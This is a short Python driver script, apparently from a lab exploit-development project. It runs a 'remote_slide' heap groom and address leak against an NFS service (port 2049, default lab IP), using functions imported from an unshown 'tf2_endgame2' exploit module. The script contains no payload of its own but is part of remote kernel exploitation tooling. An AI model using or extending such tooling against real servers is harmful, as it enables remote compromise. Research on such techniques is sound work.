#!/usr/bin/env python3
"""slide_probe: run the proven TF-A remote_slide groom instrumented (kcore)
and dump the kc_slide_victim records (page+1 class, conns, text words)."""
import os
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
MAXV = int(os.environ.get("SL_N", "2"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402


def main():
    ch = T._new_chain()
    ch.fill96(why="slide_probe")
    sl, sv = T.remote_slide(ch, MAXV)
    print("[sl] result slide=%s info=%r" % (sl, sv), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
